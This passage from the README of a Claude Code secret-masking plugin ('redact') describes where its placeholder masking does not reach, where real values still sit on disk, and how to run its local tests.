- **A rule that can miss**: a group that repeats, with a repeat in it, such as `(?:\w+\s?)+=`, can split a text in more ways than the regex engine tries. The engine then reports no match and no error, often within one sentence, so the value goes to Claude and nobody is told. redact warns you when you add such a rule and when a session loads one, and marks it on the pane's Rules tab. It tells by the pattern and by trying it behind other text, so an odd one can still get by without a warning. Put something between the rounds that the inner repeat can't match, and a limit on them: `(?:\w+\s){1,20}=`. Without the limit a rule like that gives up too, but only behind thousands of rounds in a row.
- **Images and documents**: Claude Code lets a plugin drop or move them, not change them, so a screenshot of a secret goes out as it is.
- **Other code that sees the real values**: settings hooks (PreToolUse and PostToolUse get a tool's input, filled in unless the value went in a variable; the output they get after it holds placeholders, but for a Read's and an error's), other plugins' hooks and model calls, and telemetry that logs tool input.
- **Plan mode**: Claude Code copies the plan's file into a request, where no plugin reaches. So in that file a value that redact masks stands as its placeholder, whether Claude, a command or you put it there; a toast tells you when redact had to replace one. Each also names its session (`${REDACT_n@3b1cf2a0:?API_KEY}`), so another session that carries the plan out, or reads a copy of it, gets the right value. That works for as long as redact keeps the first session's vault; after that, a call with such a placeholder is refused. One thing still goes to Claude: a value among the first words of a prompt in plan mode, as Claude Code names the plan's file after those.
- **Managed setups**: where an organization manages Claude Code, the hooks on skills' text, the first request's context, the system prompt and injected reminders run only for a plugin the organization lists in managed settings. Where it does not let a plugin set variables, redact types the values into a shell command, and a permission request for it shows them. An "always allow" there saves the command with the values in it; a toast tells you as you are asked.
- **Parts of the system prompt**: Claude Code gives a plugin no hook for the text of `--append-system-prompt`, the prompt of a custom agent (`.claude/agents/*.md`) and the descriptions inside an MCP tool's input schema. A value in one of these goes to Claude as it is.
- **A page WebFetch reads**: Claude Code hands the page to a model that reads it for Claude, and gives a plugin no hook in between. That model gets the page as it is, so a masked value on it reaches the provider. Claude gets the answer masked.
- **Other apps**: a permission request shows the real value in the app that asks you, as redact fills it in before Claude Code asks. That is so for every tool, wherever in the call the value stands. These keep their placeholders: a shell command, the description of one, a question Claude asks you, the prompt of a WebFetch and the query of a WebSearch. An app that you open while a question stands gets it as the terminal shows it, with the value. An app on the Agent SDK, T3 Code among them, also gets the prompt of each agent Claude starts and the script of a workflow with the value in it.
- **What "always allow" saves**: a rule in your settings holds the command, the domain of a WebFetch or the name of a skill. Where that would write a masked value into your settings, redact asks you itself, and Claude Code offers no "always allow" for a question of a plugin. One question is out of its reach. With Claude Code's sandbox on, a command that connects to a new host makes the sandbox ask, and "always allow" there saves the host. If the rule it saved holds a masked value, a toast tells you, with the file to take it out of.
- **Where placeholders show**: apart from those, every surface but the terminal keeps them (the mobile app over Remote Control, the desktop app, VS Code, T3 Code), so drawing never sends a value off the terminal unless you press `show` on a desktop pane row, and the pane's draw switch is on the terminal only; so do collapsed tool groups, the plan in the dialog that asks you to approve it, the prompt history (a `!` command stands there as you typed it), the suggested next prompt while any surface but the terminal is attached, and the terminal while the pane's toggle draws it as the model reads it.
- **Context shifts**: a value is put back as it was captured. One taken from a JSON string, escapes and all, and written into a file of another format is written as captured.
- **Placeholder-shaped text**: text of a placeholder's shape that a file already holds reads as one when the vault holds its number, and is restored to that value on write. One the vault does not hold reads escaped, so writing it back gives the literal text. A file that already holds the escaped form loses its `!` on write.

Known gaps still to close are in the [roadmap](ROADMAP.md).

## Harden it

Permission rules and a managed-settings entry hold where the plugin's own guard can't: see [HARDENING.md](HARDENING.md).

## What it does on your machine

- **Storage**: your rules in `~/.claude/redact-rules.json`; in the plugin's store, `~/.claude/plugins/store/redact_*.json`, a vault per session, holding that session's real values in plain text. A vault not used for 30 days (its session neither started nor masked a new value) is dropped when a session starts; a `--resume` of that session then refuses its placeholders. The store holds 4 MiB. When it is full, redact drops the vaults unused longest and a toast says so. One session can hold some 10,000 keys or email addresses, or 2,000 database URLs. Past that it can't be masked any more: its prompts are not sent and its tool results are withheld. The message says why, and what to do: press `forget all` in `/redact`, or start a new session.
- **Files**: it reads a settings file that a Write or Edit is about to change, to compare its own entries before and after. It writes nothing but its store and your rules file, reads `~/.claude/redact-patterns.txt` once, to move an older version's patterns, and at each session start and before each prompt lists the folder it starts in, and reads its env files, its compose files and the env files those name when they changed. When a call names an env file elsewhere, it does the same for that folder, or lists the folders of the project to find it. For a command that looks through folders itself it lists those too. When a call comes near its store, it reads the store files redact has there, those of another install too, and lists your home folder once to find other `~/.claude…` folders that have some.
- **Real values Claude Code keeps**: the transcript holds placeholders in the rows Claude reads and in the tools' own records. These places still hold real values, on your machine and mostly in folders only you can read. Mind them when you back up, sync or share:
  - in the transcript: what a settings hook printed (a Stop hook that runs `git diff`), an MCP result's `_meta` and a `structuredContent` too large to show, the path of a file that Claude read when only that path holds a value, the name of a plan's file, the folder and the git branch you work in (for one named after a masked customer), and the parts of the system prompt under [Limits](#limits)
  - large output, saved in `~/.claude/projects/…/tool-results/*.txt`
  - the output of background commands, under `/tmp/claude-<uid>/`
  - the copies Claude Code makes of a file before it edits it, in `~/.claude/file-history`
  - what a failed MCP call said, in `~/.cache/claude-cli-nodejs/…/mcp-logs-*/`
  - a memory that Claude saved with a value in it, in `~/.claude/projects/…/memory`, a task that it noted, in `~/.claude/tasks`, and a workflow's script and its run file, in `~/.claude/projects/…/workflows`
  - the prompt you start a background session with (`claude --bg`), in `~/.claude/jobs`, `~/.claude/daemon/roster.json` and `~/.claude/history.jsonl`
  - a schedule that outlives the session, in `.claude/scheduled_tasks.json` in your project, which git does not ignore by itself
  - a file you write with `/export`, which holds what the terminal draws
  - the debug log (`claude --debug`), where a settings hook printed a value
  - `--output-format stream-json`: an agent's prompt, the input of a call that was refused, what a SessionStart hook printed, and the two MCP fields above
- **Network**: nothing.

## Develop

```
claude --plugin-dir plugins/redact   # loads it from source
tsc -p plugins                       # type-checks every plugin against plugins/types/
claude plugin test plugins/redact    # tests
node plugins/redact/tests/live.mjs   # tests in a real Claude Code
```

`tests/live.mjs` starts Claude Code in throwaway homes and projects, with a stand-in for the Claude API on your machine. It spends no tokens and needs no network. It looks for made-up secrets in every request, on disk and in what other apps get. You need Node 22.18 or later and git, tmux for the `terminal` scenario and a part of `plan`, openssl for `web`, and bubblewrap and socat for what `approvals` checks of Claude Code's sandbox. It has run on Linux only. Name one or more scenarios to run just those, as in `node plugins/redact/tests/live.mjs tools prompt`.

Both test sets also hold the known gaps. A check for an open gap states what should hold and names the ticket or file that describes it. It passes while the gap is open and fails once it is closed, so the fix has to make it a plain check.
